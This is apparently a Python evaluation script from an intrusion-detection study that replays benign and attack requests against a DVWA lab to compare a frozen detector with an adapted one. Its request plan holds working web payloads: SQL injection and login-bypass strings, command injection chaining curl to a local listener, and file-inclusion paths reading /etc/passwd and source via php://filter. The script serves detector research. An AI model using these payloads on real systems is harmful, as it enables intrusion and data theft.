"""Locked candidate versus original frozen detector on new DVWA challenge inputs."""
from __future__ import annotations
import argparse, hashlib, json, random, sys, tempfile
from pathlib import Path
import numpy as np

HERE=Path(__file__).resolve().parent
sys.path[:0]=[str(HERE.parent/"paper1-benign-adaptation"),
              str(HERE.parent/"dvwa-correlation-v3"),
              str(HERE.parent/"dvwa-correlation")]
import campaign as adaptation_campaign
import model_v3 as model
import detector as detector
import lab

FREEZE="7ae09d7d4d4a39d762f1edf3ca214aa89c6ebe2f23e851c865e02a2ae4eda97a"
CANDIDATE_SHA="bf918402d9297ad30ab3524d5277dd6787216ea3f2c15b9735d458f7c436e031"
SEEDS=(2026112971,2026112972,2026112973)
FAMILIES=("sqli","cmdi","lfi","sqli_login")
COHORTS={"familiar_benign":150,"unseen_value_benign":100,"unseen_field_benign":100,
         "approved_control_benign":50}
# All legitimate values intentionally absent verbatim from adaptation development and
# test. Some are longer or contain new symbol classes; all inert names.
UNSEEN_NAMES=(
    "Meridian Library ⛵📚 index", "Ariadne\tBluebird\tRegistry",
    "Quayside Cooperative 🪁 2048", "Fjord\nResearch\nCenter",
    "Rainbow Bridge (Community Center) [North Annex]",
    "Tällberg–Österåker / Å", "Kōwhai Marama & Kainga • 77",
    "Dr. Emília-O’Hara (PhD) #081", "Façade de l'Université ? Nouvelle",
    "Långfjället station № 28", "One hundred and twenty seven characters: "+
      "abcdefghijklmnopqrstuvwxyz"*4,
    "Maple Ridge Residency ᚠᚢᚦᚨᚱᚲ / Kite ✨"
)
NEWFIELDS=("display_pref","campaign_tag")
NEWFIELD_VALUES=("compact-view","2026-q4","read-only","list-mode")

def request_plan(seed,port):
    rng=random.Random(seed)
    xs=[]
    for i in range(COHORTS["familiar_benign"]):
        e=lab.benign(rng);e.cohort="familiar_benign";xs.append(e)
    for i in range(COHORTS["unseen_value_benign"]):
        e=lab.Exchange("benign","unseen_value_benign","GET","/vulnerabilities/xss_r/",
           {"name":UNSEEN_NAMES[(i+seed)%len(UNSEEN_NAMES)]})
        e.cohort="unseen_value_benign";xs.append(e)
    for i in range(COHORTS["unseen_field_benign"]):
        e=lab.Exchange("benign","unseen_field_benign","GET","/vulnerabilities/xss_r/",
           {"name":lab.FIRST_NAMES[(i+seed)%len(lab.FIRST_NAMES)],
            NEWFIELDS[i%len(NEWFIELDS)]:NEWFIELD_VALUES[(i//2)%len(NEWFIELD_VALUES)]})
        e.cohort="unseen_field_benign";xs.append(e)
    for i in range(COHORTS["approved_control_benign"]):
        cat=("novel_values_benign" if i%2==0 else "new_parameter_benign")
        e=adaptation_campaign.expanded_exchange(i,seed,cat)
        e.cohort="approved_control_benign";xs.append(e)
    for i in range(40):
        n=rng.randint(1,5)
        sql=(f"{n}' OR (5+2)>6#",f"{n}' UNION SELECT first_name,last_name FROM users WHERE 2=2#",
             f"{n}' OR 1 IN (1,2,3)#",f"{n}' AND 2<3#")[i%4]
        xs.append(lab.Exchange("attack","sqli","GET","/vulnerabilities/sqli/",
            {"id":sql,"Submit":"Submit"}))
        token=f"holdout{seed:x}{i:04x}"
        ip=(f"127.0.0.1; curl -s http://127.0.0.1:{port}/{token}" if i%2==0 else
            f"127.0.0.1; printf 'ok'; curl -s http://127.0.0.1:{port}/{token}")
        xs.append(lab.Exchange("attack","cmdi","POST","/vulnerabilities/exec/",
            {"ip":ip,"Submit":"Submit"},token=token))
        lfi=("..%2f..%2f..%2f..%2fetc%2fpasswd",
             "/etc/passwd","/etc/os-release","php://filter/convert.base64-encode/resource=index.php")[i%4]
        xs.append(lab.Exchange("attack","lfi","GET","/vulnerabilities/fi/",{"page":lfi}))
        login=("admin' OR 2>1 #","admin' #","gordonb' #","admin' AND 2=3 #")[i%4]
        xs.append(lab.Exchange("attack","sqli_login","GET","/vulnerabilities/brute/",
            {"username":login,"password":"not-the-password","Login":"Login"}))
    for e in xs:
        if not hasattr(e,"cohort"):e.cohort="attack_attempt"
    random.Random(seed+2000).shuffle(xs)
    return xs

def validate_unseen(candidate):
    # Runtime check that no specific new field was approved and all specified
    # input values differ from previous approved values. This is not proof
    # that feature encodings are disjoint.
    prof=candidate["adapted_request_profiles"]
    for f in NEWFIELDS:
        if "/vulnerabilities/xss_r/|"+f in prof["fields"]:
            raise SystemExit("unseen benign field was unexpectedly approved")
    old=set(adaptation_campaign.VALUES)|set(lab.FIRST_NAMES)
    if old.intersection(UNSEEN_NAMES):
        raise SystemExit("unseen benign names overlap existing approved examples")

def one_session(seed,bundle,candidate):
    with tempfile.TemporaryDirectory(prefix="paper1-unseen-") as temp:
        xs,per,docroot=detector.session(lambda port:request_plan(seed,port),Path(temp),True)
        if len(xs)!=560 or any(x.t_recv<=x.t_send for x in xs):
            raise RuntimeError("Physical session incomplete")
        old=model.evidence(xs,per,docroot,bundle["state"],bundle["model"])
        cand_state={**bundle["state"],"request_profiles":candidate["adapted_request_profiles"]}
        new=model.evidence(xs,per,docroot,cand_state,bundle["model"])
    state=bundle["state"];cal=np.asarray(state["calibration"])
    alert={
        "original_full":model.fused(old,cal)>state["thresholds"]["fused"],
        "original_field_only":old[:,0]>state["thresholds"]["request_novelty"],
        "adapted_three_component":model.fused(new,np.asarray(candidate["calibration"]),range(3))>candidate["threshold"]
    }
    by={"seed":seed,"requests":len(xs),"cohorts":{},"oracle":{},"models":{}}
    for cohort,n in COHORTS.items():
        ind=[i for i,e in enumerate(xs) if e.cohort==cohort]
        if len(ind)!=n:raise RuntimeError("Wrong cohort denominator: "+cohort)
        by["cohorts"][cohort]=len(ind)
    for f in FAMILIES:
        attempts=[e for e in xs if e.kind=="attack" and e.family==f]
        if len(attempts)!=40 or any(e.success is None for e in attempts):raise RuntimeError("Invalid oracle")
        by["oracle"][f]={"attempts":40,"success":sum(bool(e.success) for e in attempts)}
    for name,flags in alert.items():
        scores={}
        for cohort in COHORTS:
            ids=[i for i,e in enumerate(xs) if e.cohort==cohort]
            scores[cohort]={"alerts":int(flags[ids].sum()),"total":len(ids)}
        for f in FAMILIES:
            ids=[i for i,e in enumerate(xs) if e.kind=="attack" and e.family==f and e.success]
            scores[f]={"detected_success":int(flags[ids].sum()),"verified_success":len(ids)}
        by["models"][name]=scores
    rows=[{"index":i,"cohort":e.cohort,"family":e.family,"method":e.method,
           "status":e.status,"oracle_success":e.success if e.kind=="attack" else None,
           "flags":{name:bool(v[i]) for name,v in alert.items()}} for i,e in enumerate(xs)]
    return by,rows

def main():
    a=argparse.ArgumentParser();a.add_argument("--candidate",required=True,type=Path)
    opts=a.parse_args()
    freeze,bundle=model.verify(HERE.parent/"dvwa-correlation-v3"/"frozen",FREEZE)
    raw=opts.candidate.read_bytes().strip()
    if hashlib.sha256(raw).hexdigest()!=CANDIDATE_SHA:
        raise SystemExit("Unchanged candidate SHA does not match pinned prior-run artifact")
    candidate=json.loads(raw);validate_unseen(candidate)
    out=HERE/"output";out.mkdir(exist_ok=False)
    report={"schema":"paper1-unseen-holdout-v1","status":"measured only if all sessions complete",
            "candidate_sha256":CANDIDATE_SHA,"freeze_sha256":FREEZE,
            "seeds":list(SEEDS),"sessions":[]}
    for seed in SEEDS:
        summary,rows=one_session(seed,bundle,candidate)
        report["sessions"].append(summary)
        (out/f"rows-{seed}.jsonl").write_text("".join(json.dumps(r,sort_keys=True)+"\n" for r in rows))
        (out/f"summary-{seed}.json").write_text(json.dumps(summary,indent=2,sort_keys=True)+"\n")
        print("SESSION",seed,json.dumps(summary),flush=True)
    (out/"report.json").write_text(json.dumps(report,indent=2,sort_keys=True)+"\n")
    print("MANIFEST",json.dumps({p.name:hashlib.sha256(p.read_bytes()).hexdigest()
          for p in sorted(out.iterdir())}),flush=True)

if __name__=="__main__":main()
